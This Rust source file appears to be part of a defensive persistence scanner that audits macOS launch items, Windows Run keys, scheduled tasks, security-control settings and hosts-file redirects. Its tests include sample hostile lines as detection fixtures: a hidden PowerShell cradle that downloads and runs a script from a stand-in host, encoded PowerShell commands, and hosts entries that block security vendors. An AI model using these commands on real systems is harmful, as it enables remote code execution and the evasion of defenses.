  items: &[MacOsLaunchItem],
  config: &PersistenceAuditConfig,
) -> Vec<PersistenceFinding> {
  analyze_macos_launch_items_with_probe(items, config, |path| {
    inspect_macos_executable_kind(Path::new(path))
  })
}

fn analyze_macos_launch_items_with_probe<F>(
  items: &[MacOsLaunchItem],
  config: &PersistenceAuditConfig,
  probe_kind: F,
) -> Vec<PersistenceFinding>
where
  F: Fn(&str) -> Option<MacOsExecutableKind>,
{
  let mut spoofed_apple = Vec::new();
  let mut high_risk_unsigned = Vec::new();
  let mut pup_unsigned_agents = Vec::new();

  for item in items {
    if item.disabled {
      continue;
    }

    if is_spoofed_apple_launch_item(item) {
      spoofed_apple.push(format!(
        "{} ({}) -> {} [apple_signed={}, valid={}, adhoc={}]",
        item.label,
        item.plist_path,
        item.executable_path,
        item.codesign.is_apple_signed,
        item.codesign.signature_valid,
        item.codesign.is_adhoc
      ));
      continue;
    }

    if !item.codesign.signature_valid || item.codesign.is_adhoc {
      if is_allowlisted_macos_adhoc_binary(item) {
        continue;
      }

      let exe_kind = probe_kind(&item.executable_path);
      let line = format!(
        "{} ({}) -> {} [valid={}, adhoc={}]",
        item.label,
        item.plist_path,
        item.executable_path,
        item.codesign.signature_valid,
        item.codesign.is_adhoc
      );
      if is_high_risk_macos_unsigned_item_with_kind(item, exe_kind) {
        high_risk_unsigned.push(line);
      } else if exe_kind == Some(MacOsExecutableKind::ShebangScript) {
        // Non-suspicious `#!` scripts cannot carry a Mach-O code signature and
        // are not unsigned native binaries.
        continue;
      } else {
        pup_unsigned_agents.push(line);
      }
    }
  }

  let mut findings = Vec::new();

  if !spoofed_apple.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-macos-spoofed-apple-launchagent".into(),
      title: "Spoofed com.apple.* LaunchAgent or LaunchDaemon detected".into(),
      description: format!(
        "Detected {} persistence item(s) claiming a com.apple.* label outside /System/Library/ or pointing to a non-Apple-signed binary. This masquerading pattern indicates active malware; escalate to dedicated AV/EDR rather than silently auto-cleaning.",
        spoofed_apple.len()
      ),
      severity: 0,
      category: "malware".into(),
      indicator: Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT.into()),
      escalation: RemediationDisposition::AvEdrRequired,
      fix_package_id: None,
      details: spoofed_apple
        .into_iter()
        .take(config.max_evidence_items)
        .collect(),
    });
  }

  if !high_risk_unsigned.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-macos-high-risk-unsigned-persistence".into(),
      title: "Tampered or temp-path unsigned macOS persistence binary detected".into(),
      description: format!(
        "Detected {} high-risk tampered-signature or temp/hidden-path macOS persistence item(s). Escalate for AV/EDR investigation rather than silently auto-cleaning.",
        high_risk_unsigned.len()
      ),
      severity: 0,
      category: "malware".into(),
      indicator: Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT.into()),
      escalation: RemediationDisposition::AvEdrRequired,
      fix_package_id: None,
      details: high_risk_unsigned
        .into_iter()
        .take(config.max_evidence_items)
        .collect(),
    });
  }

  if !pup_unsigned_agents.is_empty() {
    findings.push(PersistenceFinding {
      id: "persistence-macos-unsigned-launchagent".into(),
      title: "Unsigned or ad-hoc signed macOS LaunchAgent or LaunchDaemon detected".into(),
      description: format!(
        "Detected {} LaunchAgent/LaunchDaemon item(s) executing unsigned or ad-hoc signed binaries. Eligible for reversible disable-before-delete quarantine (launchctl bootout + vault backup) after user consent.",
        pup_unsigned_agents.len()
      ),
      severity: 1,
      category: "malware".into(),
      indicator: Some(INDICATOR_MACOS_UNSIGNED_LAUNCHAGENT.into()),
      escalation: RemediationDisposition::ReversibleQuarantine,
      fix_package_id: None,
      details: pup_unsigned_agents
        .into_iter()
        .take(config.max_evidence_items)
        .collect(),
    });
  }

  findings
}

// ---------------------------------------------------------------------------
// Native OS Read-Only Collectors
// ---------------------------------------------------------------------------

#[cfg(any(target_os = "macos", all(unix, test)))]
fn run_command_with_timeout(
  mut cmd: std::process::Command,
  timeout: std::time::Duration,
  max_output_bytes: usize,
) -> Result<std::process::Output, String> {
  use std::process::Stdio;
  use std::time::{Duration, Instant};

  cmd
    .stdin(Stdio::null())
    .stdout(Stdio::piped())
    .stderr(Stdio::piped());

  let mut child = cmd
    .spawn()
    .map_err(|err| format!("failed to spawn command: {err}"))?;

  let cap = max_output_bytes as u64;
  let spawn_reader = |pipe: Option<std::process::ChildStdout>| {
    pipe.map(|stdout| {
      std::thread::spawn(move || {
        let mut buf = Vec::new();
        let mut limited = stdout.take(cap);
        let _ = limited.read_to_end(&mut buf);
        let mut rem = limited.into_inner();
        let _ = std::io::copy(&mut rem, &mut std::io::sink());
        buf
      })
    })
  };
  let stdout_handle = spawn_reader(child.stdout.take());
  let stderr_handle = child.stderr.take().map(|stderr| {
    std::thread::spawn(move || {
      let mut buf = Vec::new();
      let mut limited = stderr.take(cap);
      let _ = limited.read_to_end(&mut buf);
      let mut rem = limited.into_inner();
      let _ = std::io::copy(&mut rem, &mut std::io::sink());
      buf
    })
  });

  let deadline = Instant::now() + timeout;
  let status = loop {
    match child.try_wait() {
      Ok(Some(st)) => break st,
      Ok(None) => {
        if Instant::now() >= deadline {
          let _ = child.kill();
          let _ = child.wait();
          if let Some(h) = stdout_handle {
            let _ = h.join();
          }
          if let Some(h) = stderr_handle {
            let _ = h.join();
          }
          return Err(format!("command timed out after {}ms", timeout.as_millis()));
        }
        std::thread::sleep(Duration::from_millis(20));
      }
      Err(err) => {
        let _ = child.kill();
        let _ = child.wait();
        return Err(format!("failed waiting for command: {err}"));
      }
    }
  };

  let stdout = stdout_handle
    .and_then(|h| h.join().ok())
    .unwrap_or_default();
  let stderr = stderr_handle
    .and_then(|h| h.join().ok())
    .unwrap_or_default();

  Ok(std::process::Output {
    status,
    stdout,
    stderr,
  })
}

#[cfg(target_os = "macos")]
fn verify_macos_binary_codesign(exe_path: &Path) -> CodeSignStatus {
  use std::process::Command;

  let mut verify_cmd = Command::new("/usr/bin/codesign");
  verify_cmd
    .args(["--verify", "--strict", "--"])
    .arg(exe_path);
  let verify_ok =
    match run_command_with_timeout(verify_cmd, CODESIGN_TIMEOUT, CODESIGN_MAX_OUTPUT_BYTES) {
      Ok(out) => out.status.success(),
      Err(err) => {
        warn!(
          path = %exe_path.display(),
          error = %err,
          "codesign --verify timed out or failed; failing closed"
        );
        return CodeSignStatus::default();
      }
    };

  let mut details_cmd = Command::new("/usr/bin/codesign");
  details_cmd.args(["-dvv", "--"]).arg(exe_path);
  let details_stderr =
    match run_command_with_timeout(details_cmd, CODESIGN_TIMEOUT, CODESIGN_MAX_OUTPUT_BYTES) {
      Ok(out) => String::from_utf8_lossy(&out.stderr).into_owned(),
      Err(err) => {
        warn!(
          path = %exe_path.display(),
          error = %err,
          "codesign -dvv timed out or failed; failing closed"
        );
        return CodeSignStatus::default();
      }
    };

  parse_codesign_details(verify_ok, &details_stderr)
}

#[cfg(target_os = "macos")]
fn collect_macos_launch_items(config: &PersistenceAuditConfig) -> Vec<MacOsLaunchItem> {
  use std::collections::HashMap;

  let mut dirs = Vec::new();
  if let Some(home) = dirs::home_dir() {
    dirs.push(home.join("Library/LaunchAgents"));
  }
  dirs.push(PathBuf::from("/Library/LaunchAgents"));
  dirs.push(PathBuf::from("/Library/LaunchDaemons"));

  let mut items = Vec::new();
  let mut codesign_cache: HashMap<PathBuf, CodeSignStatus> = HashMap::new();

  for dir in dirs {
    let Ok(rd) = std::fs::read_dir(&dir) else {
      continue;
    };

    let mut inspected = 0usize;
    for entry in rd.flatten() {
      if inspected >= config.max_plists_per_dir {
        break;
      }
      let path = entry.path();
      if path
        .extension()
        .and_then(|e| e.to_str())
        .is_none_or(|ext| !ext.eq_ignore_ascii_case("plist"))
      {
        continue;
      }
      inspected += 1;

      let Ok(xml) = read_regular_file_bounded(&path, config.max_plist_bytes) else {
        continue;
      };
      let Ok(plist) = parse_launchd_plist(&xml) else {
        continue;
      };
      if plist.disabled {
        continue;
      }

      let Some(raw_exe) = plist.target_executable() else {
        continue;
      };
      let exe_path = expand_home_prefix_macos(raw_exe);
      if !exe_path.is_file() {
        continue;
      }

      let label = plist.label.clone().unwrap_or_else(|| {
        path
          .file_stem()
          .and_then(|s| s.to_str())
          .unwrap_or("unknown")
          .to_string()
      });

      let codesign = codesign_cache
        .entry(exe_path.clone())
        .or_insert_with(|| verify_macos_binary_codesign(&exe_path))
        .clone();

      items.push(MacOsLaunchItem {
        plist_path: path.to_string_lossy().into_owned(),
        label,
        executable_path: exe_path.to_string_lossy().into_owned(),
        disabled: plist.disabled,
        codesign,
      });
    }
  }

  items
}

#[cfg(target_os = "macos")]
fn expand_home_prefix_macos(raw: &str) -> PathBuf {
  if let Some(rest) = raw.strip_prefix("~/") {
    if let Some(home) = dirs::home_dir() {
      return home.join(rest);
    }
  }
  PathBuf::from(raw)
}

#[cfg(target_os = "windows")]
fn collect_windows_run_entries() -> Vec<WindowsRunEntry> {
  use winreg::RegKey;
  use winreg::enums::{HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE};

  // Deliberately excludes `RunOnce` keys, which legitimate Windows installers
  // routinely use for post-reboot cleanup scripts inside `%TEMP%`.
  let mut entries = Vec::new();
  let keys = [
    (
      HKEY_CURRENT_USER,
      "HKCU",
      r"Software\Microsoft\Windows\CurrentVersion\Run",
    ),
    (
      HKEY_CURRENT_USER,
      "HKCU",
      r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
    ),
    (
      HKEY_LOCAL_MACHINE,
      "HKLM",
      r"Software\Microsoft\Windows\CurrentVersion\Run",
    ),
    (
      HKEY_LOCAL_MACHINE,
      "HKLM",
      r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run",
    ),
  ];

  for (hive, hive_name, subkey) in keys {
    let Ok(key) = RegKey::predef(hive).open_subkey(subkey) else {
      continue;
    };
    for (value_name, raw_val) in key.enum_values().flatten() {
      entries.push(WindowsRunEntry {
        hive: hive_name.to_string(),
        key_path: subkey.to_string(),
        value_name,
        command: raw_val.to_string(),
      });
    }
  }

  entries
}

#[cfg(any(target_os = "windows", test))]
fn decode_schtasks_output(bytes: &[u8]) -> String {
  if let Some(rest) = bytes.strip_prefix(&[0xFF, 0xFE]) {
    let units: Vec<u16> = rest
      .chunks_exact(2)
      .map(|c| u16::from_le_bytes([c[0], c[1]]))
      .collect();
    return String::from_utf16_lossy(&units);
  }
  if let Some(rest) = bytes.strip_prefix(&[0xFE, 0xFF]) {
    let units: Vec<u16> = rest
      .chunks_exact(2)
      .map(|c| u16::from_be_bytes([c[0], c[1]]))
      .collect();
    return String::from_utf16_lossy(&units);
  }
  // Heuristic for BOM-less UTF-16LE XML emitted by schtasks.exe pipes on Windows.
  if bytes.len() >= 4 && bytes.len() % 2 == 0 && bytes[1] == 0 && bytes[3] == 0 {
    let units: Vec<u16> = bytes
      .chunks_exact(2)
      .map(|c| u16::from_le_bytes([c[0], c[1]]))
      .collect();
    return String::from_utf16_lossy(&units);
  }
  String::from_utf8_lossy(bytes).into_owned()
}

#[cfg(target_os = "windows")]
fn run_schtasks_query(
  schtasks_path: &Path,
  args: &[&str],
  config: &PersistenceAuditConfig,
) -> Option<String> {
  use std::os::windows::process::CommandExt;
  use std::process::{Command, Stdio};
  use std::time::{Duration, Instant};

  const CREATE_NO_WINDOW: u32 = 0x0800_0000;

  let mut child = Command::new(schtasks_path)
    .args(args)
    .stdin(Stdio::null())
    .stdout(Stdio::piped())
    .stderr(Stdio::null())
    .creation_flags(CREATE_NO_WINDOW)
    .spawn()
    .ok()?;

  let max_bytes = config.max_schtasks_stdout_bytes as u64;
  let reader_handle = child.stdout.take().map(|stdout| {
    std::thread::spawn(move || {
      let mut buf = Vec::new();
      let mut limited = stdout.take(max_bytes);
      let _ = limited.read_to_end(&mut buf);
      // Drain any remaining bytes beyond `max_bytes` into sink so `schtasks.exe`
      // does not stall on a full pipe or exit non-zero with a broken pipe while
      // keeping buffered memory strictly capped at `max_bytes`.
      let mut remainder = limited.into_inner();
      let _ = std::io::copy(&mut remainder, &mut std::io::sink());
      buf
    })
  });

  let deadline = Instant::now() + Duration::from_secs(config.schtasks_timeout_secs);
  let mut succeeded = false;
  loop {
    match child.try_wait() {
      Ok(Some(status)) => {
        succeeded = status.success();
        break;
      }
      Ok(None) => {
        if Instant::now() >= deadline {
          warn!(
            timeout_secs = config.schtasks_timeout_secs,
            args = ?args,
            "schtasks.exe query exceeded timeout; terminating child process"
          );
          let _ = child.kill();
          let _ = child.wait();
          break;
        }
        std::thread::sleep(Duration::from_millis(50));
      }
      Err(_) => {
        let _ = child.kill();
        let _ = child.wait();
        break;
      }
    }
  }

  let stdout_bytes = reader_handle
    .and_then(|h| h.join().ok())
    .unwrap_or_default();

  if !succeeded || stdout_bytes.is_empty() {
    return None;
  }

  Some(decode_schtasks_output(&stdout_bytes))
}

#[cfg(target_os = "windows")]
fn collect_windows_scheduled_tasks(config: &PersistenceAuditConfig) -> Vec<ScheduledTaskEntry> {
  let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
  let schtasks_path = PathBuf::from(sys_root).join(r"System32\schtasks.exe");
  if !schtasks_path.is_file() {
    return Vec::new();
  }

  // Primary query: locale-independent Task Scheduler XML (`/query /xml ONE`),
  // falling back to CSV (`/query /fo CSV /v`) only if XML query or parsing fails.
  if let Some(xml) = run_schtasks_query(&schtasks_path, &["/query", "/xml", "ONE"], config) {
    match parse_schtasks_xml_one(&xml, config.max_schtasks) {
      Ok(tasks) => return tasks,
      Err(err) => {
        warn!(error = %err, "schtasks XML query parse failed; falling back to CSV");
      }
    }
  }

  let Some(csv) = run_schtasks_query(&schtasks_path, &["/query", "/fo", "CSV", "/v"], config)
  else {
    return Vec::new();
  };
  parse_schtasks_csv(&csv, config.max_schtasks)
}

#[cfg(target_os = "windows")]
fn collect_windows_security_controls() -> WindowsSecurityControlsState {
  use windows_service::service::{ServiceAccess, ServiceState};
  use windows_service::service_manager::{ServiceManager, ServiceManagerAccess};
  use winreg::RegKey;
  use winreg::enums::HKEY_LOCAL_MACHINE;

  let mut state = WindowsSecurityControlsState::default();
  let hklm = RegKey::predef(HKEY_LOCAL_MACHINE);

  // Enterprise MDM enrollment heuristic (`HKLM\SOFTWARE\Microsoft\Enrollments\*`
  // carrying a non-empty `UPN` or `ProviderID`).
  if let Ok(enrollments) = hklm.open_subkey(r"SOFTWARE\Microsoft\Enrollments") {
    for sub_name in enrollments.enum_keys().flatten() {
      if let Ok(sub) = enrollments.open_subkey(&sub_name) {
        let has_upn = sub
          .get_value::<String, _>("UPN")
          .is_ok_and(|v| !v.trim().is_empty());
        let has_provider = sub
          .get_value::<String, _>("ProviderID")
          .is_ok_and(|v| !v.trim().is_empty());
        if has_upn || has_provider {
          state.enterprise_mdm_managed = true;
          break;
        }
      }
    }
  }

  // WinDefend service start type (4 = SERVICE_DISABLED).
  if let Ok(key) = hklm.open_subkey(r"SYSTEM\CurrentControlSet\Services\WinDefend") {
    state.windefend_start_type = key.get_value::<u32, _>("Start").ok();
  }

  // WinDefend live running state via Win32 SCM (read-only).
  if let Ok(manager) = ServiceManager::local_computer(None::<&str>, ServiceManagerAccess::CONNECT) {
    if let Ok(service) = manager.open_service("WinDefend", ServiceAccess::QUERY_STATUS) {
      if let Ok(status) = service.query_status() {
        state.windefend_running = Some(status.current_state == ServiceState::Running);
      }
    }
  }

  // Defender policy disablement keys.
  let anti_spyware_off = hklm
    .open_subkey(r"SOFTWARE\Policies\Microsoft\Windows Defender")
    .and_then(|k| k.get_value::<u32, _>("DisableAntiSpyware"))
    .is_ok_and(|v| v == 1);
  let rtp_off = hklm
    .open_subkey(r"SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection")
    .and_then(|k| k.get_value::<u32, _>("DisableRealtimeMonitoring"))
    .is_ok_and(|v| v == 1);
  state.windefend_policy_disabled = anti_spyware_off || rtp_off;

  // SmartScreen state + policy.
  if let Ok(key) = hklm.open_subkey(r"SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer") {
    state.smartscreen_enabled = key.get_value::<String, _>("SmartScreenEnabled").ok();
  }
  state.smartscreen_policy_disabled = hklm
    .open_subkey(r"SOFTWARE\Policies\Microsoft\Windows\System")
    .and_then(|k| k.get_value::<u32, _>("EnableSmartScreen"))
    .is_ok_and(|v| v == 0);

  // Windows Firewall profiles (Domain, Standard/Private, Public).
  let read_fw = |subkey: &str| -> Option<bool> {
    hklm
      .open_subkey(subkey)
      .and_then(|k| k.get_value::<u32, _>("EnableFirewall"))
      .ok()
      .map(|v| v != 0)
  };
  state.firewall_domain_enabled = read_fw(
    r"SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\DomainProfile",
  );
  state.firewall_private_enabled = read_fw(
    r"SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\StandardProfile",
  );
  state.firewall_public_enabled = read_fw(
    r"SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\PublicProfile",
  );

  state
}

// ---------------------------------------------------------------------------
// Top-level check entrypoint
// ---------------------------------------------------------------------------

/// Run the cross-platform persistence audit with the supplied configuration
/// and return structured [`Issue`]s.
pub fn check_with_config(config: &PersistenceAuditConfig) -> Result<Vec<Issue>, String> {
  config.validate()?;
  let mut findings = Vec::new();

  // 1. All OSes: hosts-file security-vendor loopback redirect check.
  let hosts_path = default_hosts_file_path();
  match audit_hosts_file_path(&hosts_path, config) {
    Ok(Some(finding)) => {
      debug!(indicator = ?finding.indicator, "hosts-file security redirect detected");
      findings.push(finding);
    }
    Ok(None) => {}
    Err(err) => {
      // Missing or restricted hosts file is logged without crashing the scan.
      warn!(path = %hosts_path.display(), error = %err, "skipped hosts-file persistence audit");
    }
  }

  // 2. Windows native persistence & security-control checks.
  #[cfg(target_os = "windows")]
  {
    let run_entries = collect_windows_run_entries();
    if let Some(finding) = analyze_windows_temp_run_entries(&run_entries, config) {
      findings.push(finding);
    }

    let schtasks = collect_windows_scheduled_tasks(config);
    findings.extend(analyze_scheduled_tasks(&schtasks, config));

    let sec_state = collect_windows_security_controls();
    findings.extend(analyze_windows_security_controls(&sec_state));
  }

  // 3. macOS LaunchAgent / LaunchDaemon spoofed-label & CodeSign audit.
  #[cfg(target_os = "macos")]
  {
    let launch_items = collect_macos_launch_items(config);
    findings.extend(analyze_macos_launch_items(&launch_items, config));
  }

  Ok(
    findings
      .iter()
      .map(|f| f.to_issue(config.max_evidence_items))
      .collect(),
  )
}

/// Run the cross-platform persistence audit with default validated settings.
pub fn check() -> Vec<Issue> {
  match check_with_config(&PersistenceAuditConfig::default()) {
    Ok(issues) => issues,
    Err(err) => {
      warn!(error = %err, "persistence audit configuration validation failed");
      Vec::new()
    }
  }
}

/// Execute `persistence_audit` and return a [`CheckOutcome`] for
/// [`crate::scanner::engine::ScanEngine`].
pub fn outcome() -> CheckOutcome {
  match check_with_config(&PersistenceAuditConfig::default()) {
    Ok(issues) => CheckOutcome::ran(CHECK_NAME, issues),
    Err(err) => CheckOutcome::error(CHECK_NAME, err),
  }
}

#[cfg(test)]
mod tests {
  use super::*;
  use crate::scanner::signature_eval::collect_indicators_from_issues;

  #[test]
  fn config_validate_accepts_defaults_and_rejects_out_of_bounds() {
    assert!(PersistenceAuditConfig::default().validate().is_ok());

    let bad = PersistenceAuditConfig {
      max_hosts_bytes: 0,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad.validate().is_err());

    let bad_plist = PersistenceAuditConfig {
      max_plist_bytes: MAX_PLIST_BYTES + 1,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad_plist.validate().is_err());

    let bad_schtasks = PersistenceAuditConfig {
      max_schtasks: 0,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad_schtasks.validate().is_err());

    let bad_ev = PersistenceAuditConfig {
      max_evidence_items: 0,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad_ev.validate().is_err());

    let bad_stdout = PersistenceAuditConfig {
      max_schtasks_stdout_bytes: 1024,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad_stdout.validate().is_err());

    let bad_timeout = PersistenceAuditConfig {
      schtasks_timeout_secs: 0,
      ..PersistenceAuditConfig::default()
    };
    assert!(bad_timeout.validate().is_err());
  }

  #[test]
  fn hosts_parser_ignores_microsoft_telemetry_and_dev_subdomains() {
    let privacy_hosts = "\
# Standard Windows telemetry privacy blocklist (must NOT trigger malware alert)
0.0.0.0 vortex.data.microsoft.com
0.0.0.0 watson.telemetry.microsoft.com
0.0.0.0 settings-win.data.microsoft.com
127.0.0.1 telemetry.microsoft.com
127.0.0.1 dev.justfixit.ai
127.0.0.1 staging.justfixit.ai
";
    let hits = parse_hosts_security_redirects(privacy_hosts);
    assert!(
      hits.is_empty(),
      "privacy/telemetry or dev subdomain hosts entries must not false-positive, got {hits:?}"
    );
    assert!(analyze_hosts_redirects(&hits, &PersistenceAuditConfig::default()).is_none());

    // Specific security/update Microsoft hostnames and exact JustFixIt hosts MUST trigger.
    let malicious = "\
0.0.0.0 update.microsoft.com
0.0.0.0 definitionupdates.microsoft.com
127.0.0.1 wdcp.microsoft.com
::1 security.microsoft.com
127.0.0.1 justfixit.ai
127.0.0.1 api.justfixit.ai
";
    let malicious_hits = parse_hosts_security_redirects(malicious);
    let domains: Vec<&str> = malicious_hits.iter().map(|h| h.hostname.as_str()).collect();
    assert_eq!(
      domains,
      vec![
        "update.microsoft.com",
        "definitionupdates.microsoft.com",
        "wdcp.microsoft.com",
        "security.microsoft.com",
        "justfixit.ai",
        "api.justfixit.ai",
      ]
    );
  }

  #[test]
  fn hosts_parser_detects_ipv4_ipv6_unspecified_vendor_redirects_and_ignores_comments() {
    let sample = "\u{feff}\
# Standard localhost entries
127.0.0.1 localhost
::1 localhost ip6-localhost
# Commented out vendor entry must be ignored
# 127.0.0.1 microsoft.com
127.0.0.1 download.windowsupdate.com   virustotal.com. # inline comment
0.0.0.0   malwarebytes.com notmicrosoft.com microsoft.com.evil.test
::1       updates.justfixit.ai
::        defender.microsoft.com
10.0.0.5  microsoft.com
127.0.0.1 my-local-dev.test
";
    let hits = parse_hosts_security_redirects(sample);
    let domains: Vec<&str> = hits.iter().map(|h| h.hostname.as_str()).collect();
    assert_eq!(
      domains,
      vec![
        "download.windowsupdate.com",
        "virustotal.com",
        "malwarebytes.com",
        "updates.justfixit.ai",
        "defender.microsoft.com",
      ]
    );

    let finding = analyze_hosts_redirects(&hits, &PersistenceAuditConfig::default()).unwrap();
    assert_eq!(
      finding.indicator.as_deref(),
      Some(INDICATOR_HOSTS_SECURITY_VENDOR_LOOPBACK)
    );
    assert_eq!(finding.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(finding.severity, 0);

    let issue = finding.to_issue(16);
    assert!(issue_requires_av_edr_escalation(&issue));
    let collected = collect_indicators_from_issues(&[issue]);
    assert!(
      collected
        .iter()
        .any(|i| i == INDICATOR_HOSTS_SECURITY_VENDOR_LOOPBACK)
    );
  }

  #[test]
  fn hosts_parser_returns_empty_for_clean_hosts_file() {
    let clean = "127.0.0.1 localhost\n::1 localhost\n192.168.1.10 router.lan\n";
    let hits = parse_hosts_security_redirects(clean);
    assert!(hits.is_empty());
    assert!(analyze_hosts_redirects(&hits, &PersistenceAuditConfig::default()).is_none());
  }

  #[test]
  fn bounded_file_reader_enforces_size_cap_and_rejects_symlinks() {
    let dir = tempfile::tempdir().unwrap();
    let regular = dir.path().join("hosts");
    std::fs::write(&regular, "127.0.0.1 virustotal.com\n").unwrap();

    let cfg = PersistenceAuditConfig::default();
    let finding = audit_hosts_file_path(&regular, &cfg).unwrap().unwrap();
    assert_eq!(
      finding.indicator.as_deref(),
      Some(INDICATOR_HOSTS_SECURITY_VENDOR_LOOPBACK)
    );

    // Oversized file fails closed.
    let big = dir.path().join("oversized");
    std::fs::write(&big, vec![b'a'; 5000]).unwrap();
    let err = read_regular_file_bounded(&big, 4096).unwrap_err();
    assert!(err.contains("exceeds maximum cap"), "unexpected err: {err}");

    // Symlink fails closed on Unix.
    #[cfg(unix)]
    {
      let link = dir.path().join("hosts-link");
      std::os::unix::fs::symlink(&regular, &link).unwrap();
      let err = read_regular_file_bounded(&link, 4096).unwrap_err();
      assert!(
        err.contains("non-regular or symlinked"),
        "unexpected err: {err}"
      );
    }
  }

  #[test]
  fn windows_temp_run_detector_flags_appdata_temp_and_script_wrappers() {
    let entries = vec![
      WindowsRunEntry {
        hive: "HKCU".into(),
        key_path: r"Software\Microsoft\Windows\CurrentVersion\Run".into(),
        value_name: "OneDrive".into(),
        command: r#""C:\Users\alice\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background"#
          .into(),
      },
      WindowsRunEntry {
        hive: "HKCU".into(),
        key_path: r"Software\Microsoft\Windows\CurrentVersion\Run".into(),
        value_name: "WinUpdateSvc".into(),
        command: r#""C:\Users\alice\AppData\Local\Temp\svchost_upd.exe" --quiet"#.into(),
      },
      WindowsRunEntry {
        hive: "HKCU".into(),
        key_path: r"Software\Microsoft\Windows\CurrentVersion\Run".into(),
        value_name: "StageScript".into(),
        command: r#"wscript.exe "%TEMP%\loader.vbs""#.into(),
      },
    ];

    let finding =
      analyze_windows_temp_run_entries(&entries, &PersistenceAuditConfig::default()).unwrap();
    assert_eq!(finding.indicator.as_deref(), Some(INDICATOR_HKCU_RUN_TEMP));
    assert_eq!(finding.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(finding.details.len(), 2);
    assert!(finding.details[0].contains("WinUpdateSvc"));
    assert!(finding.details[1].contains("StageScript"));

    let issue = finding.to_issue(16);
    assert!(issue_requires_av_edr_escalation(&issue));
    assert!(
      collect_indicators_from_issues(&[issue])
        .iter()
        .any(|i| i == INDICATOR_HKCU_RUN_TEMP)
    );
  }

  #[test]
  fn windows_temp_run_detector_clean_for_legitimate_entries() {
    let entries = vec![WindowsRunEntry {
      hive: "HKCU".into(),
      key_path: r"Software\Microsoft\Windows\CurrentVersion\Run".into(),
      value_name: "Steam".into(),
      command: r#""C:\Program Files (x86)\Steam\steam.exe" -silent"#.into(),
    }];
    assert!(
      analyze_windows_temp_run_entries(&entries, &PersistenceAuditConfig::default()).is_none()
    );
  }

  #[test]
  fn windows_temp_run_detector_ignores_runonce_installer_cleanup() {
    let entries = vec![
      WindowsRunEntry {
        hive: "HKCU".into(),
        key_path: r"Software\Microsoft\Windows\CurrentVersion\RunOnce".into(),
        value_name: "InstallerCleanup".into(),
        command: r#"C:\Users\alice\AppData\Local\Temp\postinstall_cleanup.exe /delete"#.into(),
      },
      WindowsRunEntry {
        hive: "HKLM".into(),
        key_path: r"Software\Microsoft\Windows\CurrentVersion\RunOnce".into(),
        value_name: "TempRebootTask".into(),
        command: r#"wscript.exe "%TEMP%\finish_setup.vbs""#.into(),
      },
    ];
    assert!(
      analyze_windows_temp_run_entries(&entries, &PersistenceAuditConfig::default()).is_none(),
      "RunOnce keys used by legitimate installers for reboot cleanup must not be flagged"
    );
  }

  #[test]
  fn schtasks_csv_and_xml_parsers_detect_encoded_powershell_hidden_cradles_and_pup_popups() {
    let csv = concat!(
      "\"HostName\",\"TaskName\",\"Next Run Time\",\"Status\",\"Logon Mode\",\"Task To Run\",\"Author\"\r\n",
      "\"PC1\",\"\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule\",\"N/A\",\"Ready\",\"Interactive\",\"C:\\Windows\\System32\\usoclient.exe StartScan\",\"Microsoft\"\r\n",
      "\"HostName\",\"TaskName\",\"Next Run Time\",\"Status\",\"Logon Mode\",\"Task To Run\",\"Author\"\r\n",
      "\"PC1\",\"\\SystemHealthSync\",\"12:00\",\"Ready\",\"Interactive\",\"powershell.exe -NoProfile -WindowStyle Hidden -Enc SQBFAFgA\",\"SYSTEM\"\r\n",
      "\"PC1\",\"\\CloudSyncCradle\",\"12:05\",\"Ready\",\"Interactive\",\"powershell -w hidden -c \"\"IEX (New-Object Net.WebClient).DownloadString('https://bad.example/p.ps1')\"\"\",\"alice\"\r\n",
      "\"PC1\",\"\\DisabledLegacy\",\"N/A\",\"Disabled\",\"Interactive\",\"powershell.exe -EncodedCommand SQBFAFgA\",\"alice\"\r\n",
      "\"PC1\",\"\\DailyDealsPopup\",\"13:00\",\"Ready\",\"Interactive\",\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe https://deals.example/promo\",\"alice\"\r\n",
      "\"PC1\",\"\\SafePowerShellEncoding\",\"14:00\",\"Ready\",\"Interactive\",\"powershell.exe -File C:\\Scripts\\report.ps1 -Encoding UTF8 -ErrorAction Stop\",\"alice\"\r\n"
    );

    let parsed = parse_schtasks_csv(csv, 64);
    assert_eq!(parsed.len(), 6);

    // Ensure `-Encoding` and `-ErrorAction` do NOT false-positive as `-EncodedCommand`.
    assert!(!has_encoded_powershell_command(
      r"powershell.exe -File C:\Scripts\report.ps1 -Encoding UTF8 -ErrorAction Stop"
    ));
    assert!(has_encoded_powershell_command(
      "powershell.exe -NoProfile -ec SQBFAFgA"
    ));
    assert!(has_encoded_powershell_command(
      r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe /EncodedCommand SQBFAFgA"
    ));

    let findings = analyze_scheduled_tasks(&parsed, &PersistenceAuditConfig::default());
    assert_eq!(findings.len(), 2);

    let malware = findings
      .iter()
      .find(|f| f.id == "persistence-windows-encoded-powershell-schtask")
      .unwrap();
    assert_eq!(
      malware.indicator.as_deref(),
      Some(INDICATOR_SCHTASK_ENCODED_POWERSHELL)
    );
    assert_eq!(malware.escalation, RemediationDisposition::AvEdrRequired);
    assert_eq!(malware.details.len(), 2); // DisabledLegacy skipped!
    assert_eq!(
      malware.fix_package_id.as_deref(),
      Some("com.justfixit.security.defender-deep-scan")
    );

    let pup = findings
